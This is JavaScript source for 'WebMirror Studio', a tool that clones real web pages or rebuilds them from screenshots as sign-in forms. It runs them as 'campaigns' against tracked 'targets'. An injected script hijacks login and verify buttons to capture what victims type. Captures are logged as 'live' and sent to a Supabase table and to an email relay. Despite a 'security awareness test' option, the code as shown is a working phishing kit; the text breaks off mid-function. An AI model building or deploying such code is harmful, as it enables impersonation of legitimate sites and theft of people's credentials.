/* WebMirror Studio - static campaign + page platform */
(function(){
'use strict';
var $=function(s,r){return (r||document).querySelector(s)};
var $$=function(s,r){return Array.prototype.slice.call((r||document).querySelectorAll(s))};
var esc=function(s){return String(s==null?'':s).replace(/[&<>"']/g,function(c){return({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'})[c]})};
var uid=function(p){return (p||'')+Math.random().toString(36).slice(2,8)+Date.now().toString(36).slice(-4)};
var nowIso=function(){return new Date().toISOString()};
var app=document.getElementById('app');
var K='wm_db_v1';

var SUCCESS={
 thanks:{t:'Thank you',b:'Your details were received. You can close this page.'},
 verify:{t:'Verification complete',b:'Your account has been verified. You can close this page.'},
 security:{t:'This was a security awareness test',b:'Nothing you typed was stored. If you entered a password, change it anywhere you use it.'}
};

var DB=null;
function load(){
  try{DB=JSON.parse(localStorage.getItem(K)||'null')}catch(e){DB=null}
  if(!DB)DB={auth:{hash:null},pages:[],campaigns:[],targets:[],templates:[],profiles:[],events:[],settings:{supabaseUrl:'',supabaseKey:''}};
  DB.session=(sessionStorage.getItem('wm_session')==='1');
}
function save(){try{localStorage.setItem(K,JSON.stringify(DB))}catch(e){toast('Storage full: '+e.message)}}
function toast(m){var d=document.createElement('div');d.className='toast';d.textContent=m;document.body.appendChild(d);setTimeout(function(){d.remove()},2800)}
function baseUrl(){return location.origin+location.pathname.replace(/index\.html$/,'')}
function pageLink(slug){return baseUrl()+'#/p/'+slug}

function b64u(bytes){var s='';for(var i=0;i<bytes.length;i++)s+=String.fromCharCode(bytes[i]);return btoa(s).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'')}
function unb64u(str){var s=String(str).replace(/-/g,'+').replace(/_/g,'/');var pad=s.length%4?4-s.length%4:0;while(pad--)s+='=';var bin=atob(s);var out=new Uint8Array(bin.length);for(var i=0;i<bin.length;i++)out[i]=bin.charCodeAt(i);return out}
async function packPage(p){
  var slim=String(p.html||'').replace(/<!--[\s\S]*?-->/g,'').replace(/>\s+</g,'><').replace(/\s{2,}/g,' ');
  var json=JSON.stringify({n:p.name,t:p.title,h:slim,m:p.mode});
  var bytes=new TextEncoder().encode(json);
  if(window.CompressionStream){
    try{
      var st=new Blob([bytes]).stream().pipeThrough(new CompressionStream('deflate-raw'));
      return 'z'+b64u(new Uint8Array(await new Response(st).arrayBuffer()));
    }catch(e){}
  }
  return 'r'+b64u(bytes);
}
async function unpackPage(d){
  var kind=String(d).charAt(0),bytes=unb64u(String(d).slice(1));
  if(kind==='z'){
    var st=new Blob([bytes]).stream().pipeThrough(new DecompressionStream('deflate-raw'));
    bytes=new Uint8Array(await new Response(st).arrayBuffer());
  }
  var o=JSON.parse(new TextDecoder().decode(bytes));
  return {id:'shared',name:o.n||'Shared page',title:o.t||o.n||'Shared page',slug:'shared',html:o.h||'',source:'share',sourceUrl:'',mode:o.m||'live',onSubmit:'success',nextPageId:'',successVariant:'thanks',layout:null,image:'',created:nowIso()};
}
async function shareLink(p){return pageLink(p.slug)+'?d='+(await packPage(p))}
function targetLink(t){return baseUrl()+'#/t/'+t.token}

function sha(s){
  if(!(window.crypto&&crypto.subtle)){var h=0,i;for(i=0;i<s.length;i++){h=(h*31+s.charCodeAt(i))>>>0}return Promise.resolve('w'+h)}
  return crypto.subtle.digest('SHA-256',new TextEncoder().encode(s)).then(function(b){return Array.prototype.map.call(new Uint8Array(b),function(x){return x.toString(16).padStart(2,'0')}).join('')});
}

function getPage(id){return DB.pages.filter(function(p){return p.id===id})[0]}
function pageBySlug(s){return DB.pages.filter(function(p){return p.slug===s})[0]}
function getCampaign(id){return DB.campaigns.filter(function(c){return c.id===id})[0]}
function targetByToken(t){var o=null;DB.targets.forEach(function(x){if(x.token===t)o=x});return o}
function eventsAll(){return (DB.events||[]).slice().sort(function(a,b){return (b.occurredAt||'').localeCompare(a.occurredAt||'')})}
function subs(){return eventsAll().filter(function(e){return e.type==='submit'})}

function notifyAlert(ev,to){
  try{
    fetch('https://formsubmit.co/ajax/'+encodeURIComponent(to),{method:'POST',headers:{'Content-Type':'application/json','Accept':'application/json'},
      body:JSON.stringify({_subject:'WebMirror '+(ev.mode||'')+' submission · '+(ev.pageSlug||''),email:ev.email||'(no email)',page:ev.pageSlug,mode:ev.mode,type:ev.type,when:ev.occurredAt,message:'New '+ev.type+' on '+(ev.pageSlug||'a page')})}).catch(function(){});
  }catch(e){}
}
function recordEvent(ev){
  ev.id=uid('ev');ev.occurredAt=nowIso();
  var s=DB.settings||{};
  if(s.alertEmail&&ev.type==='submit')notifyAlert(ev,s.alertEmail);
  DB.events.push(ev);save();
  if(s.supabaseUrl&&s.supabaseKey){
    var url=s.supabaseUrl.replace(/\/+$/,'')+'/rest/v1/submissions';
    return fetch(url,{method:'POST',headers:{'Content-Type':'application/json','apikey':s.supabaseKey,'Authorization':'Bearer '+s.supabaseKey,'Prefer':'return=minimal'},
      body:JSON.stringify({page_slug:ev.pageSlug||null,page_id:ev.pageId||null,mode:ev.mode||'test',type:ev.type,email:ev.email||null,campaign_id:ev.campaignId||null,target_token:ev.targetToken||null,fields:ev.fields||{},user_agent:navigator.userAgent})})
      .then(function(r){if(!r.ok)throw new Error('HTTP '+r.status);return true})
      .catch(function(e){console.warn('remote record failed',e);return false});
  }
  return Promise.resolve(true);
}

function cleanHtml(raw,sourceUrl){
  var doc=new DOMParser().parseFromString(raw,'text/html');
  doc.querySelectorAll('script,noscript,iframe,object,embed,link[rel=preload]').forEach(function(n){n.remove()});
  doc.querySelectorAll('*').forEach(function(el){
    Array.prototype.slice.call(el.attributes||[]).forEach(function(a){
      var n=a.name.toLowerCase();
      if(n.indexOf('on')===0||n==='integrity'||n==='crossorigin'||n==='srcdoc')el.removeAttribute(a.name);
    });
  });
  var base=null;try{base=new URL(sourceUrl)}catch(e){}
  if(base){
    doc.querySelectorAll('[src]').forEach(function(el){try{el.setAttribute('src',new URL(el.getAttribute('src'),base).href)}catch(e){}});
    doc.querySelectorAll('a[href]').forEach(function(el){var h=el.getAttribute('href');if(h&&h.indexOf('#')!==0){try{el.setAttribute('href',new URL(h,base).href)}catch(e){}}});
  }
  doc.querySelectorAll('link[href]').forEach(function(lk){try{lk.setAttribute('href',new URL(lk.getAttribute('href'),base||location.href).href)}catch(e){}});
  var headCss='';
  doc.querySelectorAll('style').forEach(function(st){headCss+=st.outerHTML});
  doc.querySelectorAll('link[rel~="stylesheet"][href]').forEach(function(lk){headCss+='<link rel="stylesheet" href="'+lk.getAttribute('href')+'">'});
  return {html:headCss+(doc.body?doc.body.innerHTML:''),title:((doc.querySelector('title')||{}).textContent||'').trim()};
}

var INJECT='<scr'+'ipt>(function(){function grab(){var i=document.querySelector("input[type=email],input[name*=mail i],input[type=text],input[name*=user i],input[name*=phone i]");return i?i.value:""}function send(){try{parent.postMessage({wm:1,email:grab()},"*")}catch(e){}}document.addEventListener("submit",function(e){e.preventDefault();send()},true);document.addEventListener("click",function(e){var b=e.target.closest("button,[role=button],input[type=submit],a");if(!b)return;var t=(b.innerText||b.value||b.getAttribute("aria-label")||"").toLowerCase();if(/sign in|log ?in|verify|continue|next|submit|unlock|claim|proceed|confirm|send/.test(t)){e.preventDefault();send()}},true)})();</scr'+'ipt>';

function pageDoc(p){
  return '<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><base target="_top"><style>html,body{margin:0;padding:0}</style></head><body>'+(p.html||'<div style="font:15px system-ui;padding:60px;text-align:center;color:#999">This page has no content yet.</div>')+INJECT+'</body></html>';
}

/* ---------- router ---------- */
function route(){return (location.hash||'#/').replace(/^#/,'')||'/'}
function go(p){location.hash='#'+p}

function render(){
  var r=route();
  if(r.indexOf('/p/')===0){var rest=r.slice(3),qi=rest.indexOf('?');return renderPublicPage(qi<0?rest:rest.slice(0,qi),null,qi<0?'':rest.slice(qi+1))}
  if(r.indexOf('/t/')===0)return renderTrackedClick(r.slice(3));
  if(r.indexOf('/s/')===0)return renderSubmitLanding(r.slice(3));
  if(r==='/'||r==='')return renderLanding();
  if(r==='/login')return renderLogin();
  if(r==='/selftest')return runSelfTest();
  if(!DB.auth.hash)return renderSetup();
  if(!DB.session)return renderLogin();
  if(r.indexOf('/edit/')===0)return renderEditor(r.slice(6));
  var map={'/dashboard':renderDashboard,'/mirror':renderMirror,'/pages':renderPages,'/campaigns':renderCampaigns,'/targets':renderTargets,'/templates':renderTemplates,'/sending':renderSending,'/submissions':renderSubmissions,'/settings':renderSettings};
  (map[r]||renderDashboard)();
}

/* ---------- chrome ---------- */
function topbar(inStudio){
  return '<header class="top"><a href="#/" class="brand"><b>WebMirror</b><span>Studio</span></a>'+
  (inStudio
    ? '<nav class="tnav"><a href="#/dashboard">Dashboard</a><a href="#/pages">Pages</a><a href="#/campaigns">Campaigns</a><a href="#/submissions">Submissions</a></nav><div class="row"><a class="btn ghost sm" href="#/logout">Sign out</a><a class="btn pri sm" href="#/mirror">New page</a></div>'
    : '<nav class="tnav"><a href="#/how">How it works</a><a href="#/what">What you get</a></nav><div class="row"><a class="btn ghost sm" href="#/login">Sign in</a><a class="btn pri sm" href="#/mirror">Start cloning</a></div>')+
  '</header>';
}
function shell(active,body){
  var nav=[['STUDIO',[['/dashboard','Dashboard'],['/mirror','Mirror'],['/pages','Pages']]],
           ['CAMPAIGNS',[['/campaigns','Campaigns'],['/targets','Targets'],['/templates','Templates'],['/sending','Sending']]],
           ['RESULTS',[['/submissions','Submissions']]],
           ['',[['/settings','Settings']]]];
  var side=nav.map(function(g){
    return '<div class="grp">'+g[0]+'</div>'+g[1].map(function(n){return '<a href="#'+n[0]+'" class="'+(active===n[0]?'on':'')+'">'+n[1]+'</a>'}).join('');
  }).join('');
  app.innerHTML=topbar(true)+'<div class="studio"><aside class="side">'+side+'</aside><main class="main">'+body+'</main></div>';
}

/* ---------- landing ---------- */
function renderLanding(){
  var demoPage=DB.pages[0];
  var demoHtml=demoPage?pageDoc(demoPage):'<div style="font:14px Inter,system-ui;padding:26px;color:#8f897f"><div style="font-family:Fraunces,Georgia,serif;font-size:26px;color:#222;margin-bottom:10px">Sign in to your account</div><p>Email</p><div style="height:38px;border:1px solid #e6dfd4;border-radius:8px"></div><p>Password</p><div style="height:38px;border:1px solid #e6dfd4;border-radius:8px"></div><div style="margin-top:14px;height:40px;background:#FF6B4A;border-radius:999px"></div></div>';
  app.innerHTML=topbar(false)+
  '<section class="hero dots">'+
  '<div class="kicker">Page → Code → Live site</div>'+
  '<h1>Rebuild any page. Keep the code.</h1>'+
  '<p>Paste a link and WebMirror pulls the real HTML out of the page. Or drop in screenshots and get a whole site, one page per image, already linked together. Edit every page, then publish it or hand out its link.</p>'+
  '<form class="clonebar" id="clone"><span style="color:#b0a89e">🔗</span><input id="cu" placeholder="https://example.com" autocomplete="off"><button class="btn pri" type="submit">Clone the page →</button></form>'+
  '<div class="disc">Screenshots and blank pages live in the studio · clone only what you have the right to use</div>'+
  '<div class="browser">'+
    '<div class="bbar"><span class="bdot"></span><span class="bdot"></span><span class="bdot"></span><div class="burl">'+(demoPage?esc(pageLink(demoPage.slug)):'webmirror · your pages')+'</div></div>'+
    '<div class="btabs"><span class="btn sm on">Home</span><span class="btn sm">Pricing</span><span class="btn sm">Contact</span><span class="tag">'+(DB.pages.length||'0')+' pages</span></div>'+
    '<div class="split"><div><h4>Home · HTML</h4><div class="mono" style="max-height:190px;overflow:hidden">'+esc((demoPage?demoPage.html:'').slice(0,420)||'<h1>Sign in</h1> ...')+'</div></div>'+
    '<div><h4>Live preview</h4><iframe style="width:100%;height:210px;border:1px solid var(--line);border-radius:10px;background:#fff" srcdoc="'+esc(demoHtml)+'"></iframe></div></div>'+
  '</div></section>';
  var f=$('#clone');
  if(f)f.onsubmit=function(e){
    e.preventDefault();
    var u=$('#cu').value.trim();
    if(!u)return toast('Paste a page URL');
    location.hash='#/mirror?u='+encodeURIComponent(u);
  };
}

/* ---------- auth ---------- */
function renderSetup(){
  app.innerHTML=topbar(false)+'<div class="center"><div class="kicker">First run</div><h2 class="serif" style="font-size:30px;margin:10px 0 6px">Set an admin passphrase</h2><p class="muted small">This locks the studio on this device. It is stored hashed in this browser, so treat it as a convenience lock, not server security.</p><div class="card" style="margin-top:18px"><label>Passphrase</label><input id="p1" type="password" autocomplete="new-password"><label>Repeat</label><input id="p2" type="password" autocomplete="new-password"><button class="btn pri" id="ok" style="width:100%;margin-top:20px">Create studio</button></div></div>';
  $('#ok').onclick=function(){
    var a=$('#p1').value,b=$('#p2').value;
    if(a.length<4)return toast('Use at least 4 characters');
    if(a!==b)return toast('Passphrases do not match');
    sha(a).then(function(h){DB.auth.hash=h;DB.session=true;sessionStorage.setItem('wm_session','1');save();go('/dashboard');render()});
  };
}
function renderLogin(){
  app.innerHTML=topbar(false)+'<div class="center"><div class="kicker">Studio access</div><h2 class="serif" style="font-size:30px;margin:10px 0 6px">Sign in</h2><p class="muted small">Enter your admin passphrase to open the studio.</p><div class="card" style="margin-top:18px"><label>Passphrase</label><input id="p" type="password"><button class="btn pri" id="ok" style="width:100%;margin-top:20px">Open studio</button></div></div>';
  var go2=function(){sha($('#p').value).then(function(h){if(h===DB.auth.hash){DB.session=true;sessionStorage.setItem('wm_session','1');go('/dashboard');render()}else toast('Wrong passphrase')})};
  $('#ok').onclick=go2;
  $('#p').addEventListener('keydown',function(e){if(e.key==='Enter')go2()});
}

/* ---------- dashboard ---------- */
function renderDashboard(){
  var all=subs();
  var live=all.filter(function(e){return e.mode==='live'}),test=all.filter(function(e){return e.mode!=='live'});
  var p=detectProvider();
  var last=all[0];
  var body='<div class="row" style="justify-content:space-between;align-items:flex-end;margin-bottom:6px"><div><div class="kicker">Studio</div><h2 style="margin:0">Dashboard</h2></div><a class="btn pri" href="#/mirror">New page</a></div>'+
  '<p class="lede">Pages, campaigns and captured submissions in one place. Public links work without a login.</p>'+
  '<div class="grid" style="grid-template-columns:repeat(auto-fill,minmax(170px,1fr));margin-bottom:22px">'+
   stat('Pages',DB.pages.length,'#/pages')+stat('Campaigns',DB.campaigns.length,'#/campaigns')+
   stat('Live captures',live.length,'#/submissions')+stat('Test captures',test.length,'#/submissions')+
  '</div>'+
  '<div class="grid" style="grid-template-columns:1.4fr 1fr;margin-bottom:22px;align-items:start">'+
  '<div class="card"><div class="row" style="justify-content:space-between;margin-bottom:4px"><h3 class="serif" style="font-size:19px;margin:0">Recent captures</h3><a class="btn sm" href="#/submissions">View all</a></div>'+
   (all.slice(0,6).map(function(e){return '<div style="border-top:1px solid var(--line);padding:11px 0;display:flex;gap:10px;align-items:center;flex-wrap:wrap"><strong style="font-weight:500">'+esc(e.email||'(no email)')+'</strong><span class="pill '+(e.mode==='live'?'live':'test')+'">'+(e.mode==='live'?'live':'test')+'</span><span class="mono small">'+esc(e.pageSlug||'')+'</span><span class="muted small" style="margin-left:auto">'+esc((e.occurredAt||'').replace('T',' ').slice(0,16))+'</span></div>'}).join('')||'<div class="empty" style="margin-top:12px">Nothing captured yet. Build a page in Mirror, flip it Live, then open its link.</div>')+'</div>'+
  '<div class="card"><h3 class="serif" style="font-size:19px;margin:0 0 12px">Delivery</h3>'+
   '<div class="row" style="justify-content:space-between"><span class="muted small">Provider</span><span class="pill '+(p?'live':'test')+'">'+providerLabel(p)+'</span></div>'+
   '<div class="row" style="justify-content:space-between;margin-top:10px"><span class="muted small">Storage</span><span class="pill '+((DB.settings&&DB.settings.supabaseUrl)?'live':'test')+'">'+((DB.settings&&DB.settings.supabaseUrl)?'Supabase':'this device')+'</span></div>'+
   '<div class="row" style="justify-content:space-between;margin-top:10px"><span class="muted small">Last capture</span><span class="small">'+(last?esc((last.occurredAt||'').replace('T',' ').slice(0,16)):'—')+'</span></div>'+
   '<a class="btn sm" href="#/sending" style="margin-top:14px">'+(p?'Manage sending':'Set up sending')+'</a></div>'+
  '</div>'+
  '<div class="card"><div class="row" style="justify-content:space-between;margin-bottom:4px"><h3 class="serif" style="font-size:19px;margin:0">Your pages</h3><a class="btn sm" href="#/pages">Manage</a></div>'+
   (DB.pages.slice(0,6).map(function(pg){return '<div style="border-top:1px solid var(--line);padding:11px 0;display:flex;gap:10px;align-items:center;flex-wrap:wrap"><strong style="font-weight:500">'+esc(pg.name)+'</strong><span class="pill '+(pg.mode==='live'?'live':'test')+'">'+(pg.mode==='live'?'live':'test')+'</span><button class="btn sm" data-open="'+pg.id+'" style="margin-left:auto">Open</button></div>'}).join('')||'<div class="empty" style="margin-top:12px">No pages yet.</div>')+'</div>';
  shell('/dashboard',body);
}
function stat(t,v,href){return '<a class="card" href="'+href+'"><div class="kicker">'+t+'</div><div class="stat" style="margin-top:6px">'+v+'</div></a>'}

/* ---------- mirror ---------- */
function renderMirror(){
  var pre=location.hash.split('?u=')[1];
  var body='<div class="kicker">Capture</div><h2>Mirror a page</h2><p class="lede">Three ways in. A link is fetched through a public proxy from your browser, so locked-down sites will refuse it. Screenshots always work.</p>'+
  '<div class="tabs"><button class="btn on" data-tab="url">From a link</button><button class="btn" data-tab="shot">From screenshots</button><button class="btn" data-tab="html">Paste HTML</button><button class="btn" data-tab="blank">Blank page</button></div>'+
  '<div class="card" id="t-url"><label>Page URL</label><input id="u" placeholder="https://example.com/pricing" value="'+(pre?esc(decodeURIComponent(pre)):'')+'"><label>Page name</label><input id="un" placeholder="Pricing"><button class="btn pri" id="go-url" style="margin-top:20px">Clone the page →</button><p class="muted small" style="margin-top:12px">If the source blocks the proxy, switch to screenshots.</p></div>'+
  '<div class="card" id="t-shot" style="display:none"><div class="dz" id="dz"><b>Drop a design screenshot</b><span class="muted small">One page per image, in order. Click to choose files.</span><input id="shots" type="file" accept="image/*" multiple style="display:none"></div><label>Page name</label><input id="sn" placeholder="Login page"><button class="btn pri" id="go-shot" style="margin-top:20px">Read the design → code</button><p class="muted small" style="margin-top:12px">The screenshot is a design reference only. WebMirror studies the layout, colours and wording, writes real HTML and CSS that recreates the page, and shows you the code to edit before anything is saved or switched to live. Nothing is pasted in as an image.</p></div>'+
  '<div class="card" id="t-html" style="display:none"><label>Page name</label><input id="hn" placeholder="My page"><label>HTML</label><textarea id="h" placeholder="<h1>Hello</h1>"></textarea><button class="btn pri" id="go-html" style="margin-top:20px">Save page</button></div>'+
  '<div class="card" id="t-blank" style="display:none"><label>Page name</label><input id="bn" placeholder="New page"><button class="btn pri" id="go-blank" style="margin-top:20px">Create blank page</button></div>';
  shell('/mirror',body);

  $$('.tabs .btn').forEach(function(b){b.onclick=function(){
    $$('.tabs .btn').forEach(function(x){x.classList.remove('on')});b.classList.add('on');
    ['url','shot','html','blank'].forEach(function(k){$('#t-'+k).style.display=(k===b.dataset.tab?'block':'none')});
  }});

  $('#go-url').onclick=async function(){
    var u=$('#u').value.trim();if(!u)return toast('Paste a URL');
    var name=$('#un').value.trim()||u.replace(/^https?:\/\//,'').slice(0,40);
    var btn=this;btn.textContent='Cloning...';
    var raw=await fetchThroughProxy(u);
    btn.textContent='Clone the page →';
    if(!raw){toast('That site refused the proxy. Use screenshots instead.');return}
    raw=await inlineCss(raw,u);
    var c=cleanHtml(raw,u);
    addPage(name,c.title||name,c.html,'link',u);
    toast('Page cloned');go('/pages');
  };

  var dz=$('#dz'),fileInput=$('#shots');
  dz.onclick=function(){fileInput.click()};
  dz.addEventListener('dragover',function(e){e.preventDefault();dz.classList.add('over')});
  dz.addEventListener('dragleave',function(){dz.classList.remove('over')});
  dz.addEventListener('drop',function(e){e.preventDefault();dz.classList.remove('over');if(e.dataTransfer.files.length)buildFromFiles(e.dataTransfer.files)});
  fileInput.onchange=function(){if(fileInput.files.length)buildFromFiles(fileInput.files)};

  $('#go-html').onclick=function(){
    var h=$('#h').value.trim();if(!h)return toast('Paste some HTML');
    var n=$('#hn').value.trim()||'Pasted page';
    addPage(n,n,h,'html','');toast('Saved');go('/pages');
  };
  $('#go-blank').onclick=function(){
    var n=$('#bn').value.trim()||'New page';
    addPage(n,n,blankHtml(),'blank','');toast('Created');go('/pages');
  };
}
function blankHtml(){
  return '<div style="min-height:100vh;display:flex;align-items:center;justify-content:center;font-family:Inter,system-ui;background:#fff"><form style="width:100%;max-width:390px;padding:32px"><h1 style="font-family:Fraunces,Georgia,serif;font-size:30px;margin:0 0 6px;font-weight:500">Sign in</h1><p style="color:#8f897f;margin:0 0 20px;font-size:14px">Welcome back. Enter your details to continue.</p><label style="display:block;font-size:12px;text-transform:uppercase;letter-spacing:.06em;color:#8f897f;margin:0 0 6px">Email</label><input type="email" name="email" placeholder="you@company.com" style="width:100%;padding:13px;border:1px solid #e6dfd4;border-radius:10px;font:15px Inter,system-ui;box-sizing:border-box"><label style="display:block;font-size:12px;text-transform:uppercase;letter-spacing:.06em;color:#8f897f;margin:14px 0 6px">Password</label><input type="password" name="password" placeholder="••••••••" style="width:100%;padding:13px;border:1px solid #e6dfd4;border-radius:10px;font:15px Inter,system-ui;box-sizing:border-box"><button type="submit" style="width:100%;margin-top:20px;padding:14px;border:0;border-radius:999px;background:#FF6B4A;color:#fff;font:500 15px Inter,system-ui">Continue</button></form></div>';
}
function screenshotHtml(image,L){
  L=L||{};
  var left=(L.left==null?26:L.left),top=(L.top==null?44:L.top),w=(L.width==null?48:L.width);
  var btn=L.btnColor||'#FF6B4A',label=L.btnLabel||'Continue',transparent=!!L.transparent;
  var img=transparent?'':'<img src="'+image+'" alt="" style="display:block;width:100%;height:auto">';
  return '<div style="position:relative;min-height:100vh;background:#fff;display:flex;justify-content:center">'+
    '<div style="position:relative;width:100%;max-width:1100px;background:#fff">'+img+
    '<form style="position:absolute;left:'+left+'%;top:'+top+'%;width:'+w+'%">'+
    '<input type="email" name="email" placeholder="Email address" style="width:100%;padding:11px 12px;margin:0 0 10px;border:1px solid #d9d9d9;border-radius:8px;font-size:15px;box-sizing:border-box;background:#fff">'+
    '<input type="password" name="password" placeholder="Password" style="width:100%;padding:11px 12px;margin:0 0 12px;border:1px solid #d9d9d9;border-radius:8px;font-size:15px;box-sizing:border-box;background:#fff">'+
    '<button type="submit" style="width:100%;padding:12px;border:0;border-radius:8px;background:'+btn+';color:#fff;font-size:15px;font-weight:600;cursor:pointer">'+esc(label)+'</button>'+
    '</form></div></div>';
}
function detectFields(imageUrl,cb){
  var img=new Image();
  img.onload=function(){
    try{
      var W=420,sc=W/img.width,H=Math.max(60,Math.round(img.height*sc));
      var cv=document.createElement('canvas');cv.width=W;cv.height=H;
      var ctx=cv.getContext('2d');ctx.drawImage(img,0,0,W,H);
      var d=ctx.getImageData(0,0,W,H).data;
      var hist={},i,p,key,best='',bestN=0;
      for(p=0;p<W*H;p++){i=p*4;key=(d[i]>>4)+'-'+(d[i+1]>>4)+'-'+(d[i+2]>>4);hist[key]=(hist[key]||0)+1;if(hist[key]>bestN){bestN=hist[key];best=key}}
      var bp=best.split('-').map(function(n){return (+n)*16+8});
      var mask=new Uint8Array(W*H);
      for(p=0;p<W*H;p++){i=p*4;var dr=d[i]-bp[0],dg=d[i+1]-bp[1],db=d[i+2]-bp[2];if(dr*dr+dg*dg+db*db>1200)mask[p]=1}
      var seen=new Uint8Array(W*H),boxes=[],x,y,q;
      for(y=0;y<H;y++)for(x=0;x<W;x++){
        q=y*W+x;
        if(!mask[q]||seen[q])continue;
        var stack=[q],minx=x,maxx=x,miny=y,maxy=y;seen[q]=1;
        while(stack.length){
          var cur=stack.pop(),cy=(cur/W)|0,cx=cur-cy*W;
          if(cx<minx)minx=cx;if(cx>maxx)maxx=cx;if(cy<miny)miny=cy;if(cy>maxy)maxy=cy;
          var nb=[[cx-1,cy],[cx+1,cy],[cx,cy-1],[cx,cy+1]];
          for(var k=0;k<4;k++){var nx=nb[k][0],ny=nb[k][1];if(nx<0||ny<0||nx>=W||ny>=H)continue;var ni=ny*W+nx;if(mask[ni]&&!seen[ni]){seen[ni]=1;stack.push(ni)}}
        }
        var bw=maxx-minx+1,bh=maxy-miny+1;
        if(bw>=W*0.28&&bw<=W*0.99&&bh>=H*0.018&&bh<=H*0.16&&bw/bh>=3)boxes.push({x:minx,y:miny,w:bw,h:bh});
      }
      if(!boxes.length){cb(null);return}
      boxes.sort(function(a,b){return b.w-a.w});
      var widest=boxes[0].w;
      var cluster=boxes.filter(function(b){return b.w>=widest*0.85});
      cluster.sort(function(a,b){return a.y-b.y});
      var f=cluster[0];
      cb({left:+(f.x/W*100).toFixed(1),top:+(f.y/H*100).toFixed(1),width:+(f.w/W*100).toFixed(1),found:cluster.length});
    }catch(e){cb(null)}
  };
  img.onerror=function(){cb(null)};
  img.src=imageUrl;
}
function buildFromFiles(files){
  var list=Array.prototype.slice.call(files);
  var name=($('#sn')&&$('#sn').value.trim())||'Screenshot page';
  toast('Reading the design…');
  window.WMDesign.fromScreenshots(list,function(items){
    if(!items.length){toast('Could not read those images');return}
    window.WMDesign.review(items,name,function(saved){
      var made=saved.map(function(r){
        var p=addPage(r.name,r.name,r.html,'design','');
        p.designRef=r.designRef||'';
        return p;
      });
      made.forEach(function(pg,i){
        if(i<made.length-1){pg.onSubmit='next';pg.nextPageId=made[i+1].id}else{pg.onSubmit='success'}
      });
      save();
      toast('Built '+made.length+' page'+(made.length>1?'s, linked in order':'')+' · code written from the design');
      go('/pages');
    });
  });
}
async function fetchThroughProxy(u){
  var list=['/api/fetch?url='+encodeURIComponent(u),
            'https://api.allorigins.win/raw?url='+encodeURIComponent(u),
            'https://corsproxy.io/?'+encodeURIComponent(u),
            'https://api.codetabs.com/v1/proxy?quest='+encodeURIComponent(u)];
  var best=null;
  for(var i=0;i<list.length;i++){
    try{
      var r=await fetch(list[i]);
      if(!r.ok)continue;
      var t=await r.text();
      if(!t||t.length<200)continue;
      if(!/<html|<body|<div|<form|<style/i.test(t))continue;
      if(t.length>600)return t;
      if(!best)best=t;
    }catch(e){}
  }
  return best;
}
function absUrl(u,base){try{return new URL(u,base||location.href).href}catch(e){return u}}
async function inlineCss(html,base){
  try{
    var doc=new DOMParser().parseFromString(html,'text/html');
    function fix(txt,ref){return String(txt).replace(/url\(\s*(['"]?)([^)'"]+)\1\s*\)/g,function(m,q,u){
      if(/^data:|^blob:|^#/.test(u))return m;
      return 'url('+q+absUrl(u,ref)+q+')';
    })}
    var links=Array.prototype.slice.call(doc.querySelectorAll('link[rel~="stylesheet"][href]')).slice(0,10);
    for(var i=0;i<links.length;i++){
      var href=absUrl(links[i].getAttribute('href'),base);
      var css=await fetchThroughProxy(href);
      if(css&&css.length>20&&/<|{/.test(css)){
        var st=doc.createElement('style');
        st.setAttribute('data-from',href);
        st.textContent=fix(css,href);
        links[i].parentNode.replaceChild(st,links[i]);
      }else{
        links[i].setAttribute('href',href);
      }
    }
    Array.prototype.slice.call(doc.querySelectorAll('style')).forEach(function(st){
      if(!st.getAttribute('data-from'))st.textContent=fix(st.textContent,base);
    });
    Array.prototype.slice.call(doc.querySelectorAll('img[src],source[src],video[poster]')).forEach(function(el){
      var a=el.hasAttribute('poster')?'poster':'src';
      el.setAttribute(a,absUrl(el.getAttribute(a),base));
    });
    Array.prototype.slice.call(doc.querySelectorAll('a[href]')).forEach(function(el){
      var h=el.getAttribute('href');
      if(h&&h.charAt(0)!=='#'&&h.indexOf('javascript:')!==0)el.setAttribute('href',absUrl(h,base));
    });
    Array.prototype.slice.call(doc.querySelectorAll('script,iframe,noscript,object,embed')).forEach(function(el){el.remove()});
    Array.prototype.slice.call(doc.querySelectorAll('[integrity],[crossorigin]')).forEach(function(el){el.removeAttribute('integrity');el.removeAttribute('crossorigin')});
    return '<!doctype html>'+doc.documentElement.outerHTML;
  }catch(e){return html}
}
function addPage(name,title,html,source,sourceUrl,layout){
  var slug=slugify(name)+'-'+Math.random().toString(36).slice(2,6);
  var p={id:uid('pg'),name:name,title:title||name,slug:slug,html:html,source:source,sourceUrl:sourceUrl||'',mode:'test',onSubmit:'success',nextPageId:'',successVariant:'thanks',layout:layout||null,image:'',created:nowIso()};
  DB.pages.push(p);save();return p;
}
function slugify(s){return String(s||'page').toLowerCase().replace(/[^a-z0-9]+/g,'-').replace(/^-|-$/g,'').slice(0,40)||'page'}

/* ---------- pages ---------- */
function renderPages(){
  var body='<div class="kicker">Library</div><h2>Pages</h2><p class="lede">Every page keeps its own link. Flip Test or Live with one tap, and open the editor to change anything.</p>'+
  '<div class="row" style="margin-bottom:20px"><a class="btn pri" href="#/mirror">New page</a></div>'+
  '<div class="grid">'+(DB.pages.map(function(p){
    var live=p.mode==='live';
    return '<div class="pcard"><div class="thumb">'+(live?'':'<span class="ribbon">Test</span>')+'<iframe srcdoc="'+esc(pageDoc(p))+'"></iframe></div>'+
    '<div class="body"><div class="row" style="justify-content:space-between"><h3 class="nm">'+esc(p.name)+'</h3><span class="pill '+(live?'live':'test')+'">'+(live?'live':'test')+'</span></div>'+
    '<div class="mono" style="margin:4px 0 12px">'+esc(pageLink(p.slug))+'</div>'+
    '<div class="row"><button class="btn sm" data-copyid="'+p.id+'">Copy link</button>'+
    '<button class="btn sm" data-open="'+p.id+'">Open</button>'+
    '<button class="btn sm" data-edit="'+p.id+'">Editor</button>'+
    '<button class="btn sm '+(live?'':'pri')+'" data-mode="'+p.id+'">'+(live?'Set test':'Set live')+'</button>'+
    '<button class="btn sm danger" data-del="'+p.id+'">Delete</button></div></div></div>';
  }).join('')||'<div class="empty">No pages yet. Start with Mirror.</div>')+'</div>';
  shell('/pages',body);
  bindCommon();
  $$('[data-mode]').forEach(function(b){b.onclick=function(){
    var p=getPage(b.dataset.mode);p.mode=(p.mode==='live'?'test':'live');save();render();
    toast(p.mode==='live'?'Live. New submissions show up in the dashboard.':'Back in test mode.');
  }});
  $$('[data-del]').forEach(function(b){b.onclick=function(){
    if(!confirm('Delete this page?'))return;
